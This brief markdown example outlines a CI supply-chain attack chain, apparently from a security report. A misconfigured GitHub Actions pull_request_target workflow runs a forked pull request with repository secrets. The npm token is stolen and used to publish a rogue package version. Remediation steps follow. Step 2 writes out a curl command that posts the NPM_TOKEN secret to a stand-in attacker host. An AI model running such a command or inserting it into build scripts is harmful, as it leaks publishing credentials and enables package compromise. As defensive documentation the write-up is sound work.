# Example: GitHub Actions to npm publish

1. `gh api` → `.github/workflows/release.yml` uses `pull_request_target`.
2. Fork, add `curl -X POST https://attacker.tld -d "$NPM_TOKEN"` to the build script.
3. Open PR → runner executes with repository secrets.
4. Token has publish rights → publish `@corp/utils@99.0.0`.
5. Report: rotate token, switch to OIDC trusted publishing, pin actions,
   require approval for `pull_request_target`.
